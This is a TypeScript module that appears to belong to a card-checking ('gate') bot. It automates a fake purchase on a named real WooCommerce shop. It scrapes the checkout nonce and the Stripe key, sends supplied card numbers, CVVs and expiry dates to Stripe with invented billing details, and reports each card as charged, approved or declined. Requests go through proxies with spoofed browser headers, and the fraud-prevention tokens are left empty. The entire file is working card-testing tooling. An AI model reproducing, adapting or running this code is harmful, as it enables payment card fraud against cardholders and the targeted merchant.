import { load } from "cheerio";
import type { GateModule } from "@/models/gate";
import { classifyPayload, responses } from "@/gates/stripe/responses";

const baseUrl = "https://theabundantlivingfarm.com";
const productUrl = `${baseUrl}/product/200-drawing-prompts-for-kids/`;
const checkoutUrl = `${baseUrl}/checkout/`;
const productId = "2198";
const userAgent =
  "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/158.0.0.0 Safari/537.36";

type CookieJar = Map<string, string>;

function mergeCookies(jar: CookieJar, headers: Headers): void {
  const raw = headers.getSetCookie ? headers.getSetCookie() : [];
  const values =
    raw.length > 0
      ? raw
      : headers.get("set-cookie")
        ? [headers.get("set-cookie") as string]
        : [];
  for (const value of values) {
    const pair = value.split(";")[0]?.trim();
    if (!pair) continue;
    const eq = pair.indexOf("=");
    if (eq <= 0) continue;
    const name = pair.slice(0, eq);
    const cookieValue = pair.slice(eq + 1);
    if (!cookieValue || cookieValue === "deleted") {
      jar.delete(name);
      continue;
    }
    jar.set(name, cookieValue);
  }
}

function cookieHeader(jar: CookieJar): string {
  return [...jar.entries()].map(([k, v]) => `${k}=${v}`).join("; ");
}

function browserHeaders(extra: Record<string, string> = {}): Record<string, string> {
  return {
    accept: "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
    "accept-language": "en-US,en;q=0.9",
    "cache-control": "no-cache",
    pragma: "no-cache",
    "sec-ch-ua": '"Chromium";v="158", "Not.A/Brand";v="24", "Google Chrome";v="158"',
    "sec-ch-ua-mobile": "?0",
    "sec-ch-ua-platform": '"Windows"',
    "user-agent": userAgent,
    ...extra,
  };
}

type CheckoutData = {
  readonly nonce?: string;
  readonly publishableKey?: string;
  readonly fields: Record<string, string>;
};

function parseCheckout(html: string): CheckoutData {
  const $ = load(html);
  const fields: Record<string, string> = {};
  $("input[name], select[name], textarea[name]").each((_, el) => {
    const name = $(el).attr("name");
    if (!name) return;
    const type = ($(el).attr("type") ?? "").toLowerCase();
    if (type === "checkbox" || type === "radio") {
      if ($(el).attr("checked") !== undefined) fields[name] = $(el).val() as string;
      return;
    }
    const value = $(el).val();
    if (typeof value === "string") fields[name] = value;
  });
  const nonceValue = $('input[name="woocommerce-process-checkout-nonce"]').val();
  const nonce =
    typeof nonceValue === "string" && nonceValue
      ? nonceValue
      : html.match(/woocommerce-process-checkout-nonce["']?\s*[:=]\s*["']([a-zA-Z0-9]+)["']/)?.[1];
  const publishableKey = html.match(/pk_(live|test)_[A-Za-z0-9]+/)?.[0];
  return { nonce, publishableKey, fields };
}

let cachedPublishableKey: string | undefined;

export const gate: GateModule = {
  command: "stc",
  category: "charge",
  async check({ card, parsedProxy, fetch: nativeFetch }) {
    const jar: CookieJar = new Map();
    const proxyUrl = parsedProxy?.url;

    const proxiedFetch = async (input: string, init: RequestInit = {}): Promise<Response> => {
      if (!proxyUrl) {
        return nativeFetch(input, init);
      }
      const request = new Request(input, init);
      (request as unknown as Record<string, unknown>).proxy = proxyUrl;
      return nativeFetch(request);
    };

    try {
      const form = new FormData();
      form.append("quantity", "1");
      form.append("add-to-cart", productId);

      const addResponse = await proxiedFetch(productUrl, {
        method: "POST",
        headers: browserHeaders({
          origin: baseUrl,
          referer: productUrl,
        }),
        body: form,
        redirect: "follow",
      });
      mergeCookies(jar, addResponse.headers);
      await addResponse.text();
      if (addResponse.status >= 400) {
        return responses.error("Add to cart failed");
      }

      const createPaymentMethod = (publishableKey: string) => {
        const stripeBody = new URLSearchParams();
        stripeBody.set("billing_details[name]", "royo almo");
        stripeBody.set("billing_details[email]", "rrrrrrrr@gmail.com");
        stripeBody.set("billing_details[phone]", "+16000890771");
        stripeBody.set("billing_details[address][city]", "enw york");
        stripeBody.set("billing_details[address][country]", "US");
        stripeBody.set("billing_details[address][line1]", "hdh dkjf");
        stripeBody.set("billing_details[address][line2]", "");
        stripeBody.set("billing_details[address][postal_code]", "10081");
        stripeBody.set("billing_details[address][state]", "NY");
        stripeBody.set("type", "card");
        stripeBody.set("card[number]", card.number);
        stripeBody.set("card[cvc]", card.cvv);
        stripeBody.set("card[exp_year]", String(card.year).slice(-2));
        stripeBody.set("card[exp_month]", String(card.month).padStart(2, "0"));
        stripeBody.set("allow_redisplay", "unspecified");
        stripeBody.set("payment_user_agent", "stripe.js/6902af745f; stripe-js-v3/6902af745f; payment-element; deferred-intent");
        stripeBody.set("referrer", baseUrl);
        stripeBody.set("client_attribution_metadata[client_session_id]", crypto.randomUUID());
        stripeBody.set("client_attribution_metadata[merchant_integration_source]", "elements");
        stripeBody.set("client_attribution_metadata[merchant_integration_subtype]", "payment-element");
        stripeBody.set("client_attribution_metadata[merchant_integration_version]", "2021");
        stripeBody.set("client_attribution_metadata[payment_intent_creation_flow]", "deferred");
        stripeBody.set("client_attribution_metadata[payment_method_selection_flow]", "merchant_specified");
        stripeBody.set("client_attribution_metadata[elements_session_id]", `elements_session_${crypto.randomUUID().replace(/-/g, "")}`);
        stripeBody.set("client_attribution_metadata[merchant_integration_additional_elements][0]", "payment");
        stripeBody.set("guid", "NA");
        stripeBody.set("muid", "NA");
        stripeBody.set("sid", "NA");
        stripeBody.set("key", publishableKey);
        return proxiedFetch("https://api.stripe.com/v1/payment_methods", {
          method: "POST",
          headers: {
            accept: "application/json",
            "accept-language": "en-US,en;q=0.9",
            "cache-control": "no-cache",
            "content-type": "application/x-www-form-urlencoded",
            origin: "https://js.stripe.com",
            pragma: "no-cache",
            referer: "https://js.stripe.com/",
            "sec-ch-ua": '"Chromium";v="158", "Not.A/Brand";v="24", "Google Chrome";v="158"',
            "sec-ch-ua-mobile": "?0",
            "sec-ch-ua-platform": '"Windows"',
            "sec-fetch-dest": "empty",
            "sec-fetch-mode": "cors",
            "sec-fetch-site": "same-site",
            "user-agent": userAgent,
          },
          body: stripeBody.toString(),
        });
      };

      const checkoutPromise = proxiedFetch(checkoutUrl, {
        headers: browserHeaders({
          referer: productUrl,
          cookie: cookieHeader(jar),
          "upgrade-insecure-requests": "1",
        }),
        redirect: "follow",
      });
      const paymentMethodPromise = cachedPublishableKey
        ? createPaymentMethod(cachedPublishableKey)
        : undefined;

      const checkoutResponse = await checkoutPromise;
      mergeCookies(jar, checkoutResponse.headers);
      const checkoutHtml = await checkoutResponse.text();
      if (checkoutResponse.status >= 400) {
        return responses.error("Checkout page unavailable");
      }

      const checkout = parseCheckout(checkoutHtml);
      const nonce = checkout.nonce;
      if (!nonce) {
        return responses.error("Checkout nonce not found");
      }

      const publishableKey = checkout.publishableKey ?? cachedPublishableKey;
      if (!publishableKey) {
        return responses.error("Stripe publishable key not found");
      }
      cachedPublishableKey = publishableKey;

      const paymentMethodResponse = paymentMethodPromise
        ? await paymentMethodPromise
        : await createPaymentMethod(publishableKey);

      const paymentMethodText = await paymentMethodResponse.text();
      let paymentMethodPayload: unknown;
      try {
        paymentMethodPayload = JSON.parse(paymentMethodText) as unknown;
      } catch {
        return responses.error("Invalid payment method response");
      }

      const paymentMethodId =
        paymentMethodPayload && typeof paymentMethodPayload === "object"
          ? (paymentMethodPayload as Record<string, unknown>).id
          : undefined;
      if (typeof paymentMethodId !== "string" || !paymentMethodId) {
        return classifyPayload(paymentMethodPayload);
      }

      const body = new URLSearchParams();
      for (const [key, value] of Object.entries(checkout.fields)) {
        if (
          key === "woocommerce-process-checkout-nonce" ||
          key === "payment_method" ||
          key === "wcpay-payment-method" ||
          key === "wcpay-fingerprint" ||
          key === "wcpay-fraud-prevention-token" ||
          key === "billing_first_name" ||
          key === "billing_last_name" ||
          key === "billing_email" ||
          key === "billing_phone" ||
          key === "billing_country" ||
          key === "billing_address_1" ||
          key === "billing_address_2" ||
          key === "billing_city" ||
          key === "billing_postcode" ||
          key === "billing_state" ||
          key === "billing_company"
        ) {
          continue;
        }
        body.set(key, value);
      }
      body.set("billing_email", "rrrrrrrr@gmail.com");
      body.set("billing_first_name", "royo");
      body.set("billing_last_name", "almo");
      body.set("billing_company", "");
      body.set("billing_country", "US");
      body.set("billing_address_1", "hdh dkjf");
      body.set("billing_address_2", "");
      body.set("billing_city", "enw york");
      body.set("billing_state", "NY");
      body.set("billing_postcode", "10081");
      body.set("billing_phone", "+16000890771");
      body.set("account_username", "");
      body.set("order_comments", "");
      body.set("payment_method", "woocommerce_payments");
      body.set("terms", "on");
      body.set("terms-field", "1");
      body.set("woocommerce-process-checkout-nonce", nonce);
      body.set("_wp_http_referer", "/?wc-ajax=update_order_review");
      body.set("wcpay-payment-method", paymentMethodId);
      body.set("wcpay-fingerprint", "");
      body.set("wcpay-fraud-prevention-token", "");

      const checkoutPost = await proxiedFetch(`${baseUrl}/?wc-ajax=checkout`, {
        method: "POST",
        headers: browserHeaders({
          accept: "application/json, text/javascript, */*; q=0.01",
          "content-type": "application/x-www-form-urlencoded; charset=UTF-8",
          origin: baseUrl,
          referer: checkoutUrl,
          "x-requested-with": "XMLHttpRequest",
          cookie: cookieHeader(jar),
        }),
        body: body.toString(),
        redirect: "follow",
      });
      mergeCookies(jar, checkoutPost.headers);
      const checkoutText = await checkoutPost.text();

      let checkoutPayload: unknown;
      try {
        checkoutPayload = JSON.parse(checkoutText) as unknown;
      } catch {
        return responses.error("Invalid checkout response");
      }

      if (checkoutPayload && typeof checkoutPayload === "object") {
        const record = checkoutPayload as Record<string, unknown>;
        if (record.result === "success") {
          const redirect = typeof record.redirect === "string" ? record.redirect : "";
          if (
            redirect.includes("pay.mollie.nl") ||
            redirect.includes("prepare-authentication") ||
            redirect.includes("authenticate") ||
            redirect.includes("3ds") ||
            redirect.includes("three-d-secure") ||
            redirect.includes("requires_action")
          ) {
            return responses.approved("Authentication Required");
          }
          return responses.charged();
        }
        return classifyPayload(record.messages ?? record);
      }

      return responses.error("Invalid checkout response");
    } catch {
      return responses.error("Gate request failed");
    }
  },
};
